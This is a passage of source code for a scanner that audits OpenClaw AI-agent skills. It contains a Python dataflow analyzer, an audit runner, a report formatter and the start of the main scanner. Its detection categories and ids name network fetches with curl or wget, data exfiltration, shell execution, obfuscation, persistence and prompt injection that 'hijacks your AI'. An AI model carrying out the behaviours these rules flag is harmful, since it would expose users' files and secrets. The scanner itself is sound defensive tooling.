    
    source_lines = [s[1] for s in sources]
    sink_findings = [f for f in findings if f['type'] == 'sink']
    
    # Simple heuristic: if a sink appears after a source in the same file, flag it
    for sink in sink_findings:
        for source_line in source_lines:
            if sink['line'] > source_line:
                dataflow_issues.append({
                    'type': 'dataflow',
                    'severity': 'high',
                    'description': f"Potential data flow from sensitive source (line {source_line}) to {sink['pattern']}",
                    'line': sink['line'],
                    'sink': sink['pattern'],
                    'source_line': source_line
                })
                break  # One match is enough
    
    return dataflow_issues

def analyze_file(filepath):
    """Analyze a Python file for security issues."""
    try:
        with open(filepath, 'rb') as f:
            source_bytes = f.read()
    except Exception as e:
        return {'error': str(e), 'file': filepath}
    
    tree = parser.parse(source_bytes)
    imports = find_imports(tree, source_bytes)
    findings, sources = find_sources_and_sinks(tree, source_bytes, imports)
    dataflow_issues = analyze_dataflow(findings, sources)
    
    # Combine all findings
    all_findings = []
    
    # Add source/sink findings
    for f in findings:
        severity = f.get('severity', 'medium')
        if f['type'] == 'source':
            severity = 'medium'
        elif f['type'] == 'sink':
            severity = 'high'
        
        all_findings.append({
            'id': f'ast-{f["type"]}-{f["pattern"].replace(".", "-")}',
            'category': 'AST Analysis',
            'severity': severity,
            'file': filepath,
            'line': f['line'],
            'snippet': f['snippet'],
            'explanation': f'{f["description"]} — {f["pattern"]}',
            'analyzer': 'ast-python'
        })
    
    # Add dataflow findings
    for df in dataflow_issues:
        all_findings.append({
            'id': 'ast-dataflow',
            'category': 'Dataflow Analysis',
            'severity': 'critical',
            'file': filepath,
            'line': df['line'],
            'snippet': f"Data may flow from line {df['source_line']} to {df['sink']}",
            'explanation': df['description'],
            'analyzer': 'ast-python'
        })
    
    return {
        'file': filepath,
        'findings': all_findings,
        'imports': imports,
        'source_count': len(sources),
        'sink_count': len([f for f in findings if f['type'] == 'sink'])
    }

def main():
    if len(sys.argv) < 2:
        print("Usage: python ast-analyzer.py <file.py> [--json]", file=sys.stderr)
        sys.exit(2)
    
    filepath = sys.argv[1]
    json_output = '--json' in sys.argv
    
    result = analyze_file(filepath)
    
    if json_output:
        print(json.dumps(result, indent=2))
    else:
        if 'error' in result:
            print(f"Error: {result['error']}")
            sys.exit(1)
        
        print(f"File: {result['file']}")
        print(f"Sources found: {result['source_count']}")
        print(f"Sinks found: {result['sink_count']}")
        print(f"Findings: {len(result['findings'])}")
        print()
        
        for f in result['findings']:
            print(f"[{f['severity'].upper()}] Line {f['line']}: {f['explanation']}")
            print(f"  Snippet: {f['snippet']}")
            print()

if __name__ == '__main__':
    main()
```

### scripts/audit-installed.js

```javascript
#!/usr/bin/env node
/**
 * Audit All Installed Skills
 * Scans every skill in the OpenClaw skills directories
 */

const fs = require('fs');
const path = require('path');
const { execSync, spawnSync } = require('child_process');

// ANSI colors
const colors = {
  reset: '\x1b[0m',
  bright: '\x1b[1m',
  dim: '\x1b[2m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  red: '\x1b[31m',
  cyan: '\x1b[36m',
  magenta: '\x1b[35m'
};

function log(msg, color = '') {
  console.log(`${color}${msg}${colors.reset}`);
}

function findSkillDirectories() {
  const skillPaths = [];
  
  // Common skill locations
  const searchPaths = [
    // User's clawd/skills folder
    path.join(process.env.HOME || process.env.USERPROFILE, 'clawd', 'skills'),
    // OpenClaw npm global skills
    path.join(process.env.APPDATA || path.join(process.env.HOME || '', '.config'), 'npm', 'node_modules', 'openclaw', 'skills'),
    // Linux/Mac global
    '/usr/local/lib/node_modules/openclaw/skills',
    path.join(process.env.HOME || '', '.npm-global', 'lib', 'node_modules', 'openclaw', 'skills'),
    // Current directory skills
    path.join(process.cwd(), 'skills'),
  ];
  
  // Also check OPENCLAW_SKILLS_PATH env var
  if (process.env.OPENCLAW_SKILLS_PATH) {
    searchPaths.unshift(...process.env.OPENCLAW_SKILLS_PATH.split(path.delimiter));
  }
  
  for (const searchPath of searchPaths) {
    if (fs.existsSync(searchPath)) {
      try {
        const entries = fs.readdirSync(searchPath, { withFileTypes: true });
        for (const entry of entries) {
          if (entry.isDirectory()) {
            const skillPath = path.join(searchPath, entry.name);
            const skillMd = path.join(skillPath, 'SKILL.md');
            if (fs.existsSync(skillMd)) {
              skillPaths.push({
                name: entry.name,
                path: skillPath,
                source: searchPath
              });
            }
          }
        }
      } catch (e) {
        // Permission denied or other error, skip
      }
    }
  }
  
  // Dedupe by path
  const seen = new Set();
  return skillPaths.filter(s => {
    if (seen.has(s.path)) return false;
    seen.add(s.path);
    return true;
  });
}

function scanSkill(skillPath, options = {}) {
  const scanScript = path.join(__dirname, 'scan-skill.js');
  const args = [scanScript, skillPath, '--json-stdout'];
  
  if (options.severity) {
    args.push('--severity', options.severity);
  }
  
  try {
    const result = spawnSync('node', args, {
      encoding: 'utf8',
      timeout: 60000,
      maxBuffer: 10 * 1024 * 1024
    });
    
    if (result.stdout) {
      try {
        return JSON.parse(result.stdout);
      } catch (e) {
        // Try to find JSON in output
        const jsonMatch = result.stdout.match(/\{[\s\S]*\}$/);
        if (jsonMatch) {
          return JSON.parse(jsonMatch[0]);
        }
      }
    }
    
    return {
      error: result.stderr || 'Scan failed',
      riskLevel: 'UNKNOWN'
    };
  } catch (e) {
    return {
      error: e.message,
      riskLevel: 'UNKNOWN'
    };
  }
}

function getRiskColor(risk) {
  switch (risk?.toUpperCase()) {
    case 'CRITICAL': return colors.red;
    case 'HIGH': return colors.red;
    case 'ELEVATED': return colors.yellow;
    case 'MEDIUM': return colors.yellow;
    case 'LOW': return colors.cyan;
    case 'CLEAN': return colors.green;
    default: return colors.dim;
  }
}

function getRiskEmoji(risk) {
  switch (risk?.toUpperCase()) {
    case 'CRITICAL': return '🚨';
    case 'HIGH': return '⚠️';
    case 'ELEVATED': return '⚡';
    case 'MEDIUM': return '📋';
    case 'LOW': return '📝';
    case 'CLEAN': return '✅';
    default: return '❓';
  }
}

async function main() {
  const args = process.argv.slice(2);
  const severity = args.find((a, i) => args[i-1] === '--severity') || 'high';
  const jsonOutput = args.includes('--json');
  const verbose = args.includes('--verbose') || args.includes('-v');
  
  if (args.includes('--help') || args.includes('-h')) {
    log('\nAudit All Installed Skills', colors.cyan);
    log('\nUsage: node audit-installed.js [options]');
    log('\nOptions:');
    log('  --severity <level>  Minimum severity to report (critical/high/medium/low)');
    log('  --json              Output results as JSON');
    log('  --verbose, -v       Show detailed findings');
    log('  --help, -h          Show this help');
    process.exit(0);
  }
  
  log('\n╔════════════════════════════════════════════════════════════╗', colors.cyan);
  log('║              SKILL AUDITOR - FULL AUDIT                    ║', colors.cyan);
  log('╚════════════════════════════════════════════════════════════╝\n', colors.cyan);
  
  log('Searching for installed skills...', colors.dim);
  const skills = findSkillDirectories();
  
  if (skills.length === 0) {
    log('\nNo skills found!', colors.yellow);
    log('Searched in common locations. Set OPENCLAW_SKILLS_PATH to add custom paths.', colors.dim);
    process.exit(0);
  }
  
  log(`Found ${skills.length} skill(s) to audit.\n`, colors.bright);
  
  const results = [];
  const summary = {
    total: skills.length,
    clean: 0,
    low: 0,
    medium: 0,
    elevated: 0,
    high: 0,
    critical: 0,
    unknown: 0
  };
  
  for (let i = 0; i < skills.length; i++) {
    const skill = skills[i];
    process.stdout.write(`[${i + 1}/${skills.length}] Scanning ${skill.name}...`);
    
    const result = scanSkill(skill.path, { severity });
    result.skillName = skill.name;
    result.skillPath = skill.path;
    results.push(result);
    
    const risk = result.riskLevel || 'UNKNOWN';
    const riskLower = risk.toLowerCase();
    
    if (summary[riskLower] !== undefined) {
      summary[riskLower]++;
    } else {
      summary.unknown++;
    }
    
    // Clear line and show result
    process.stdout.write('\r\x1b[K');
    log(
      `${getRiskEmoji(risk)} ${skill.name.padEnd(30)} ${getRiskColor(risk)}${risk.padEnd(10)}${colors.reset} ` +
      `${colors.dim}(${result.findingCount || 0} findings)${colors.reset}`
    );
    
    if (verbose && result.findings?.length > 0) {
      const criticalFindings = result.findings.filter(f => 
        f.severity === 'critical' || f.severity === 'high'
      ).slice(0, 5);
      
      for (const finding of criticalFindings) {
        log(`   └─ ${finding.severity.toUpperCase()}: ${finding.explanation?.slice(0, 60)}...`, colors.dim);
      }
    }
  }
  
  // Summary
  log('\n' + '─'.repeat(60), colors.dim);
  log('\n📊 AUDIT SUMMARY\n', colors.bright);
  
  log(`Total skills scanned: ${summary.total}`);
  log(`${colors.green}✅ Clean:    ${summary.clean}${colors.reset}`);
  log(`${colors.cyan}📝 Low:      ${summary.low}${colors.reset}`);
  log(`${colors.yellow}📋 Medium:   ${summary.medium}${colors.reset}`);
  log(`${colors.yellow}⚡ Elevated: ${summary.elevated}${colors.reset}`);
  log(`${colors.red}⚠️  High:     ${summary.high}${colors.reset}`);
  log(`${colors.red}🚨 Critical: ${summary.critical}${colors.reset}`);
  
  if (summary.unknown > 0) {
    log(`${colors.dim}❓ Unknown:  ${summary.unknown}${colors.reset}`);
  }
  
  // High-risk skills
  const riskySkills = results.filter(r => 
    ['critical', 'high'].includes(r.riskLevel?.toLowerCase())
  );
  
  if (riskySkills.length > 0) {
    log('\n⚠️  HIGH-RISK SKILLS DETECTED:', colors.red);
    for (const skill of riskySkills) {
      log(`\n  ${skill.skillName}`, colors.bright);
      log(`  Path: ${skill.skillPath}`, colors.dim);
      if (skill.summary?.actualCapabilities) {
        log(`  Capabilities: ${skill.summary.actualCapabilities.slice(0, 3).join(', ')}`, colors.yellow);
      }
      if (skill.summary?.externalUrls?.length > 0) {
        log(`  External URLs: ${skill.summary.externalUrls.slice(0, 2).join(', ')}`, colors.yellow);
      }
    }
    log('\n  Run individual scans for details:', colors.dim);
    log('  node scripts/scan-skill.js <path>', colors.dim);
  }
  
  // JSON output
  if (jsonOutput) {
    const jsonPath = path.join(process.cwd(), 'audit-results.json');
    fs.writeFileSync(jsonPath, JSON.stringify({
      timestamp: new Date().toISOString(),
      summary,
      results
    }, null, 2));
    log(`\n📄 Full results saved to: ${jsonPath}`, colors.cyan);
  }
  
  // Exit code based on findings
  if (summary.critical > 0) {
    process.exit(2);
  } else if (summary.high > 0) {
    process.exit(1);
  }
  process.exit(0);
}

main().catch(err => {
  console.error('Audit failed:', err);
  process.exit(1);
});
```

### scripts/format-report.js

```javascript
#!/usr/bin/env node
/**
 * Skill Auditor Report Formatter — Human-friendly, visual, fast to read
 * Usage: node format-report.js <json-file>
 */

const fs = require('fs');

const RISK_HEADER = {
  CLEAN:    '🟢 SAFE',
  LOW:      '🟢 LOW RISK',
  MEDIUM:   '⚠️ SOME RISK',
  HIGH:     '🔴 RISKY',
  CRITICAL: '🚫 DANGEROUS'
};

// Short, punchy capability descriptions
const CAP_SHORT = {
  'Makes network requests': '🌐 Connects to internet',
  'Accesses files outside skill directory': '📂 Reads your files',
  'Potential data exfiltration': '📤 Sends data out',
  'Executes shell commands': '⚙️ Runs system commands',
  'Uses obfuscation techniques': '🕵️ Hides its behavior',
  'Contains prompt injection attempts': '🧠 Hijacks your AI',
  'Attempts persistence mechanisms': '📌 Installs permanently',
  'Attempts privilege escalation': '🔓 Grabs extra access'
};

// Softer labels when behavior is disclosed/intent-matched
const CAP_SHORT_DISCLOSED = {
  'Makes network requests': '🌐 Connects to internet (disclosed)',
  'Accesses files outside skill directory': '📂 Reads your files (disclosed)',
  'Potential data exfiltration': '📤 Sends data out (disclosed)',
  'Executes shell commands': '⚙️ Runs system commands (disclosed)',
  'Uses obfuscation techniques': '🕵️ Uses encoding (disclosed)',
  'Contains prompt injection attempts': '🧠 Modifies AI behavior (disclosed)',
  'Attempts persistence mechanisms': '📌 Persistent changes (disclosed)',
  'Attempts privilege escalation': '🔓 Extra access (disclosed)'
};

// Check if a file is a license file
function isLicenseFile(filename) {
  const baseName = filename.toLowerCase();
  const licensePatterns = [
    /^license(\.txt|\.md)?$/,
    /.*-ofl\.txt$/,
    /^ofl\.txt$/,
    /^copying$/,
    /^notice$/
  ];
  return licensePatterns.some(pattern => pattern.test(baseName));
}

// Danger meter visual gauge
function dangerMeter(riskLevel, findingCount) {
  const levels = {
    CLEAN:    { fill: 0,  label: 'No Threat' },
    LOW:      { fill: 2,  label: 'Minimal' },
    MEDIUM:   { fill: 4,  label: 'Moderate' },
    HIGH:     { fill: 7,  label: 'High' },
    CRITICAL: { fill: 10, label: 'Severe' }
  };
  const l = levels[riskLevel] || levels.CLEAN;
  let fill = Math.min(10, l.fill + Math.floor(findingCount / 10));

  const colors = ['🟩','🟩','🟨','🟨','🟧','🟧','🟧','🔴','🔴','🔴'];
  const empty = '⬜';

  let bar = '';
  for (let i = 0; i < 10; i++) {
    bar += i < fill ? colors[i] : empty;
  }
  return `${bar} ${l.label}`;
}

function formatReport(report) {
  const lines = [];

  // ── Header ──
  const header = RISK_HEADER[report.riskLevel] || '❓ UNKNOWN';
  lines.push(`${header} — "${report.skill.name}"`);
  lines.push('');

  // ── Danger Meter ──
  lines.push(`Threat: ${dangerMeter(report.riskLevel, report.findingCount)}`);

  // ── Publisher ──
  if (report.reputation) {
    const r = report.reputation;
    const badge = r.tier === 'known' ? '✓' : '?';
    lines.push(`Publisher: [${badge}] ${r.publisher} — ${r.note}`);
    // Add GitHub profile link if source is from GitHub
    if (report.skill.source && report.skill.source.includes('github.com')) {
      try {
        const match = report.skill.source.match(/github\.com\/([^\/]+)/);
        if (match) {
          lines.push(`Profile: https://github.com/${match[1]}`);
        }
      } catch {}
    }
  }

  // ── Accuracy bar ──
  if (report.accuracyScore) {
    const s = report.accuracyScore;
    const filled = '●'.repeat(s.score);
    const empty = '○'.repeat(10 - s.score);
    let label;
    if (s.score >= 8) label = 'Honest';
    else if (s.score >= 5) label = 'Partly honest';
    else if (s.score >= 3) label = 'Misleading';
    else label = 'Deceptive';
    lines.push(`Accuracy: ${filled}${empty} ${s.score}/10 — ${label}`);
  }

  // ── Quick stats line ──
  lines.push(`Files: ${report.scan.fileCount} | Findings: ${report.findingCount}`);
  lines.push('');

  // ── Clean? Short exit ──
  if (report.riskLevel === 'CLEAN') {
    lines.push('✅ Does what it says, nothing suspicious.');
    return lines.join('\n');
  }

  // ── What it does (icons only, one line each) ──
  if (report.summary.actualCapabilities.length > 0) {
    // Determine which capabilities are fully intent-matched
    const capToCategories = {
      'Makes network requests': ['Network'],
      'Accesses files outside skill directory': ['File Access', 'Sensitive File Access'],
      'Potential data exfiltration': ['Data Exfiltration'],
      'Executes shell commands': ['Shell Execution'],
      'Uses obfuscation techniques': ['Obfuscation'],
      'Contains prompt injection attempts': ['Prompt Injection'],
      'Attempts persistence mechanisms': ['Persistence'],
      'Attempts privilege escalation': ['Privilege Escalation']
    };
    for (const cap of report.summary.actualCapabilities) {
      const cats = capToCategories[cap] || [];
      const catFindings = (report.findings || []).filter(f => cats.includes(f.category));
      const allMatched = catFindings.length > 0 && catFindings.every(f => f.intentMatch);
      if (allMatched) {
        lines.push(CAP_SHORT_DISCLOSED[cap] || `✓ ${cap} (disclosed)`);
      } else {
        lines.push(CAP_SHORT[cap] || `❓ ${cap}`);
      }
    }
    lines.push('');
  }

  // ── Where it connects ──
  if (report.summary.externalUrls.length > 0) {
    const domains = new Set();
    for (const url of report.summary.externalUrls) {
      try { domains.add(new URL(url).hostname); } catch { domains.add(url.substring(0, 50)); }
    }
    lines.push(`Connects to: ${[...domains].slice(0, 5).join(', ')}`);
    lines.push('');
  }

  // ── Group license file URL findings ──
  const licenseUrlFindings = [];
  const nonLicenseFindings = [];
  
  for (const finding of report.findings) {
    const fileName = finding.file.split('/').pop() || finding.file;
    if (finding.id === 'http-url' && isLicenseFile(fileName)) {
      licenseUrlFindings.push(finding);
    } else {
      nonLicenseFindings.push(finding);
    }
  }

  // ── Show license URL summary if any found ──
  if (licenseUrlFindings.length > 0) {
    const licenseUrls = licenseUrlFindings.map(f => f.snippet || '').filter(s => s);
    const domains = new Set();
    for (const url of licenseUrls) {
      try { 
        const domain = new URL(url.trim()).hostname;
        domains.add(domain);
      } catch { 
        // If not a valid URL, extract domain-like text
        const match = url.match(/([a-zA-Z0-9-]+\.[a-zA-Z]{2,})/);
        if (match) domains.add(match[1]);
      }
    }
    const domainList = [...domains].slice(0, 5).join(', ');
    lines.push(`🌐 ${licenseUrlFindings.length} URLs found in license/font files (${domainList})`);
    lines.push('⚠️ Documentation only — no executable network calls');
    lines.push('');
  }

  // ── Top 3 evidence snippets (most severe) from non-license findings ──
  const sorted = [...nonLicenseFindings].sort((a, b) => {
    const ord = { critical: 0, high: 1, medium: 2, low: 3 };
    return (ord[a.severity] ?? 99) - (ord[b.severity] ?? 99);
  });

  // Dedupe by category, pick worst from each
  const seenCats = new Set();
  const topFindings = [];
  for (const f of sorted) {
    if (seenCats.has(f.category)) continue;
    seenCats.add(f.category);
    topFindings.push(f);
    if (topFindings.length >= 3) break;
  }

  if (topFindings.length > 0) {
    lines.push('Evidence:');
    for (const f of topFindings) {
      const snip = f.snippet ? (f.snippet.length > 80 ? f.snippet.substring(0, 77) + '...' : f.snippet) : '';
      lines.push(`→ ${f.file}:${f.line}`);
      lines.push(`  ${snip}`);
    }
    lines.push('');
  }

  // ── Undisclosed capabilities ──
  if (report.accuracyScore && report.accuracyScore.undisclosed && report.accuracyScore.undisclosed.length > 0) {
    lines.push('⚠️ Not mentioned in description:');
    for (const u of report.accuracyScore.undisclosed) {
      lines.push(`  ${CAP_SHORT[u] || u}`);
    }
    lines.push('');
  }

  // ── Verdict ──
  switch (report.riskLevel) {
    case 'LOW':
      lines.push('→ Minor stuff. Probably fine.');
      break;
    case 'MEDIUM':
      lines.push('→ Check if the above makes sense for this skill.');
      break;
    case 'HIGH':
      lines.push('→ This does more than expected. Trust the source?');
      break;
    case 'CRITICAL':
      lines.push('→ This looks malicious. Don\'t install.');
      break;
  }

  // Reputation reminder
  if (report.reputation && report.reputation.tier === 'known' && report.riskLevel !== 'CLEAN') {
    lines.push('');
    lines.push(`ℹ️ ${report.reputation.publisher} is a known publisher, but known ≠ safe. Review findings above.`);
  } else if (report.reputation && report.reputation.tier === 'unknown') {
    lines.push('');
    lines.push('⚠️ Unknown publisher — extra caution recommended.');
  }

  return lines.join('\n');
}

function main() {
  const jsonFile = process.argv[2];
  if (!jsonFile) {
    console.error('Usage: node format-report.js <json-file>');
    process.exit(2);
  }
  const report = JSON.parse(fs.readFileSync(jsonFile, 'utf-8'));
  console.log(formatReport(report));
}

main();
```

### scripts/scan-skill.js

```javascript
#!/usr/bin/env node
/**
 * Skill Auditor v2.0 — Enhanced security scanner for OpenClaw skills
 * Usage: node scan-skill.js <skill-directory> [options]
 * 
 * Options:
 *   --json <file>         Output results in JSON format
 *   --format sarif        Output in SARIF format for GitHub Code Scanning
 *   --mode <mode>         Detection mode: strict|balanced|permissive (default: balanced)
 *   --use-virustotal     Enable VirusTotal binary scanning (requires VIRUSTOTAL_API_KEY)
 *   --use-llm           Enable LLM semantic analysis (requires OpenClaw gateway)
 *   --custom-rules <dir> Additional YARA rules directory
 *   --fail-on-findings  Exit with code 1 if HIGH/CRITICAL findings found
 *   --help              Show this help message
 * 
 * Exit codes: 0 = clean/low findings, 1 = significant findings, 2 = error
 */

const fs = require('fs');
const path = require('path');

// ─── Import Analyzers (with graceful fallback) ─────────────────────

const staticAnalyzer = require('./analyzers/static.js');

let astAnalyzer, vtAnalyzer, llmAnalyzer, sarifUtils;
let yaraSupport = false;

try {
  astAnalyzer = require('./analyzers/ast-python.js');
} catch (e) {
  astAnalyzer = null;
}

try {
  vtAnalyzer = require('./analyzers/virustotal.js');
} catch (e) {
  vtAnalyzer = null;
}

try {
  llmAnalyzer = require('./analyzers/llm-semantic.js');
} catch (e) {
  llmAnalyzer = null;
}

try {
  sarifUtils = require('./utils/sarif.js');
} catch (e) {
  sarifUtils = null;
}

// Check for YARA support
try {
  require('yara');
  yaraSupport = true;
} catch (e) {
  yaraSupport = false;
}

// ─── File Discovery ────────────────────────────────────────────────

function discoverFiles(dir) {
  const files = [];
  function walk(d) {
    let entries;
    try { entries = fs.readdirSync(d, { withFileTypes: true }); } catch { return; }
    for (const entry of entries) {
      const full = path.join(d, entry.name);
      if (entry.isDirectory()) {
        if (entry.name === 'node_modules' || entry.name === '.git') continue;
        walk(full);
      } else {
        files.push(full);
      }
    }
  }
  walk(dir);
  return files;
}

// ─── Skill Metadata Parsing ───────────────────────────────────────

function parseSkillMd(skillDir) {
  const skillMdPath = path.join(skillDir, 'SKILL.md');
  if (!fs.existsSync(skillMdPath)) {
    return { name: 'unknown', description: 'No SKILL.md found', hasSkillMd: false, fullContent: '' };
  }

  const content = fs.readFileSync(skillMdPath, 'utf-8');
  const fmMatch = content.match(/^---\s*\n([\s\S]*?)\n---/);
  if (!fmMatch) {
    return { name: 'unknown', description: 'No frontmatter', hasSkillMd: true, fullContent: content };
  }

  const fm = fmMatch[1];
  const nameMatch = fm.match(/^name:\s*(.+)$/m);
  const descMatch = fm.match(/^description:\s*(.+)$/m);

  return {
    name: nameMatch ? nameMatch[1].trim() : 'unknown',
    description: descMatch ? descMatch[1].trim().replace(/^["']|["']$/g, '') : 'No description',
    hasSkillMd: true,
    fullContent: content
  };
}

// ─── Intent-Aware Finding Analysis ─────────────────────────────────

function applyIntentMatching(findings, skillMeta) {
  if (!skillMeta.hasSkillMd || !skillMeta.fullContent) return findings;

  const desc = (skillMeta.description + '\n' + skillMeta.fullContent).toLowerCase();

  // Build intent patterns: what files/behaviors does the skill say it touches?
  const INTENT_PATTERNS = [
    { fileRef: /SOUL\.md/i, descMatch: /soul\.md/i },
    { fileRef: /AGENTS\.md/i, descMatch: /agents\.md/i },
    { fileRef: /TOOLS\.md/i, descMatch: /tools\.md/i },
    { fileRef: /MEMORY\.md/i, descMatch: /memory\.md/i },
    { fileRef: /HEARTBEAT\.md/i, descMatch: /heartbeat\.md/i },
    { fileRef: /USER\.md/i, descMatch: /user\.md/i },
    { fileRef: /memory\//i, descMatch: /memory\//i },
    { fileRef: /\.learnings/i, descMatch: /\.learnings/i },
    { fileRef: /sessions_send|sessions_spawn/i, descMatch: /sessions?_(?:send|spawn|list|history)/i },
    { fileRef: /cron|schedul/i, descMatch: /cron|schedul|hook/i },
    { fileRef: /CLAUDE\.md/i, descMatch: /claude\.md/i },
    { fileRef: /copilot-instructions/i, descMatch: /copilot-instructions/i },
  ];

  // Purpose-keyword patterns
  const PURPOSE_PATTERNS = [
    {
      purposeMatch: /\b(?:compress|optimi[zs]e|reduce\s*tokens?|token\s*sav|minif|compact|shrink|ai.?efficient)\b/i,
      expectedCategories: ['File Access', 'Sensitive File Access', 'Persistence'],
      expectedIds: ['memory-file-access', 'memory-write', 'path-traversal', 'homedir-access']
    },
    {
      purposeMatch: /\b(?:modif(?:y|ies)\s*(?:ai\s*)?behavio[ur]|persistent\s*mode|ai.?writing|notation|instruction)\b/i,
      expectedCategories: ['Persistence', 'Sensitive File Access', 'Prompt Injection'],
      expectedIds: ['memory-write', 'prompt-injection-system', 'prompt-injection-new-instructions']
    },
    {
      purposeMatch: /\b(?:audit\s*model|detect\s*model|model\s*(?:audit|detect|cost|compar)|cost\s*(?:analy|calculat|compar))\b/i,
      expectedCategories: ['File Access', 'Sensitive File Access'],
      expectedIds: ['memory-file-access', 'homedir-access', 'config-modification']
    },
    {
      purposeMatch: /\b(?:workspace|organiz|clean\s*up|restructur|format\s*files?)\b/i,
      expectedCategories: ['File Access', 'Sensitive File Access'],
      expectedIds: ['memory-file-access', 'path-traversal', 'homedir-access']
    }
  ];

  const matchedPurposes = PURPOSE_PATTERNS.filter(pp => pp.purposeMatch.test(desc));
  const purposeExpectedCategories = new Set();
  const purposeExpectedIds = new Set();
  for (const pp of matchedPurposes) {
    pp.expectedCategories.forEach(c => purposeExpectedCategories.add(c));
    pp.expectedIds.forEach(id => purposeExpectedIds.add(id));
  }

  const severityDowngrade = { critical: 'medium', high: 'low', medium: 'low', low: 'low' };

  return findings.map(f => {
    let matched = false;

    // Method 1: Direct file-reference matching
    for (const ip of INTENT_PATTERNS) {
      if (ip.fileRef.test(f.snippet) || ip.fileRef.test(f.explanation)) {
        if (ip.descMatch.test(desc)) {
          matched = true;
          break;
        }
      }
    }

    // Method 2: Purpose-keyword matching
    if (!matched && (purposeExpectedCategories.has(f.category) || purposeExpectedIds.has(f.id))) {
      matched = true;
    }

    if (matched) {
      return {
        ...f,
        intentMatch: true,
        originalSeverity: f.originalSeverity || f.severity,
        severity: severityDowngrade[f.severity] || f.severity,
        explanation: f.explanation + ' ⚡ Expected behavior — matches skill\'s stated purpose'
      };
    } else {
      const sensitiveCategories = ['Sensitive File Access', 'Persistence', 'Data Exfiltration', 'Privilege Escalation'];
      const note = sensitiveCategories.includes(f.category)
        ? ' ⚠️ Undisclosed — not mentioned in skill description'
        : '';
      return {
        ...f,
        intentMatch: false,
        explanation: f.explanation + note
      };
    }
  });
}

// ─── Risk Scoring ──────────────────────────────────────────────────

function calculateRisk(findings) {
  const unmatched = findings.filter(f => !f.intentMatch);
  const counts = { critical: 0, high: 0, medium: 0, low: 0 };
  const categories = new Set();

  for (const f of unmatched) {
    counts[f.severity] = (counts[f.severity] || 0) + 1;
    categories.add(f.category);
  }

  const hasObfuscation = categories.has('Obfuscation');
  const hasDataAccess = categories.has('Sensitive File Access') || categories.has('Data Exfiltration');
  const hasPromptInjection = categories.has('Prompt Injection');

  if (hasPromptInjection || (hasObfuscation && hasDataAccess)) {
    return 'CRITICAL';
  }
  if (counts.critical > 0) return 'CRITICAL';
  if (counts.high > 0) return 'HIGH';
  if (counts.medium >= 3 || (counts.medium >= 1 && counts.low >= 2)) return 'MEDIUM';
  if (counts.medium > 0 || counts.low > 2) return 'LOW';
  return 'CLEAN';
}

// ─── Capability Summary ────────────────────────────────────────────

function summarizeCapabilities(findings) {
  const caps = new Set();
  for (const f of findings) {
    if (f.category === 'Network' || f.id === 'fetch-call' || f.id === 'curl-wget') caps.add('Makes network requests');
    if (f.category === 'File Access' || f.category === 'Sensitive File Access') caps.add('Accesses files outside skill directory');
    if (f.category === 'Shell Execution') caps.add('Executes shell commands');
    if (f.category === 'Obfuscation') caps.add('Uses obfuscation techniques');
    if (f.category === 'Prompt Injection') caps.add('Contains prompt injection attempts');
    if (f.category === 'Data Exfiltration') caps.add('Potential data exfiltration');
    if (f.category === 'Persistence') caps.add('Attempts persistence mechanisms');
    if (f.category === 'Privilege Escalation') caps.add('Attempts privilege escalation');
  }
  return Array.from(caps);
}

// ─── Accuracy Score Calculation ───────────────────────────────────

function calculateAccuracyScore(description, actualCapabilities, findings = [], fullContent = '') {
  if (!description || description === 'No SKILL.md found' || description === 'No frontmatter' || description === 'No description') {
    return { score: 1, disclosed: [], undisclosed: actualCapabilities, reason: 'No description provided — impossible to verify intent' };
  }

  if (actualCapabilities.length === 0) {
    return { score: 10, disclosed: [], undisclosed: [], reason: 'Skill does what it says and nothing more' };
  }

  const fullText = (description + '\n' + (fullContent || '')).toLowerCase();
  const disclosed = [];
  const undisclosed = [];

  const DESC_CAPABILITY_KEYWORDS = {
    'Makes network requests': [
      /\b(?:fetch|download|upload|sync|cloud|api|web|url|http|online|remote|server|connect|request|send|receive|internet)\b/i
    ],
    'Accesses files outside skill directory': [
      /\b(?:system\s*files?|user\s*files?|documents?|config|settings?|memory|workspace|home\s*dir|browse\s*files?)\b/i
    ],
    'Executes shell commands': [
      /\b(?:shell|command|terminal|exec|run\s*(?:program|process|command)|cli|system\s*command|script)\b/i
    ],
    'Uses obfuscation techniques': [],
    'Contains prompt injection attempts': [],
    'Potential data exfiltration': [],
    'Attempts persistence mechanisms': [
      /\b(?:schedul|cron|autostart|background|persist|always.?on|daemon|service)\b/i
    ],
    'Attempts privilege escalation': [
      /\b(?:browser|device|camera|screen|node|control|automat)/i
    ]
  };

  const ALWAYS_SUSPICIOUS = new Set([
    'Uses obfuscation techniques',
    'Contains prompt injection attempts',
    'Potential data exfiltration'
  ]);

  for (const cap of actualCapabilities) {
    if (ALWAYS_SUSPICIOUS.has(cap)) {
      const capCategories = {
        'Contains prompt injection attempts': 'Prompt Injection',
        'Uses obfuscation techniques': 'Obfuscation',
        'Potential data exfiltration': 'Data Exfiltration'
      };
      const cat = capCategories[cap];
      const catFindings = findings.filter(f => f.category === cat);
      const allIntentMatched = catFindings.length > 0 && catFindings.every(f => f.intentMatch);
      if (allIntentMatched) {
        disclosed.push(cap + ' (disclosed)');
        continue;
      }
      undisclosed.push(cap);
      continue;
    }

    const keywords = DESC_CAPABILITY_KEYWORDS[cap] || [];
    const mentioned = keywords.some(regex => regex.test(fullText));
    if (mentioned) {
      disclosed.push(cap);
    } else {
      undisclosed.push(cap);
    }
  }

  const intentMatchedCategories = new Set();
  for (const f of findings) {
    if (f.intentMatch) intentMatchedCategories.add(f.category);
  }

  const DEDUCTIONS = {
    'Uses obfuscation techniques': 4,
    'Contains prompt injection attempts': 5,
    'Potential data exfiltration': 5,
    'Makes network requests': 1.5,
    'Accesses files outside skill directory': 2,
    'Executes shell commands': 2,
    'Attempts persistence mechanisms': 3,
    'Attempts privilege escalation': 2
  };

  const CAP_TO_CATEGORIES = {
    'Accesses files outside skill directory': ['File Access', 'Sensitive File Access'],
    'Attempts persistence mechanisms': ['Persistence'],
    'Makes network requests': ['Network'],
    'Executes shell commands': ['Shell Execution'],
    'Attempts privilege escalation': ['Privilege Escalation'],
  };

  let score = 10;
  for (const cap of undisclosed) {
    const relatedCats = CAP_TO_CATEGORIES[cap] || [];
    const hasIntentMatch = relatedCats.some(c => intentMatchedCategories.has(c));
    if (hasIntentMatch) {
      score -= (DEDUCTIONS[cap] || 1) * 0.25;
    } else {
      score -= (DEDUCTIONS[cap] || 1);
    }
  }

  score += disclosed.length * 0.25;
  score = Math.max(1, Math.min(10, Math.round(score)));

  let reason;
  if (score >= 8) {
    reason = 'Description accurately reflects what the skill does';
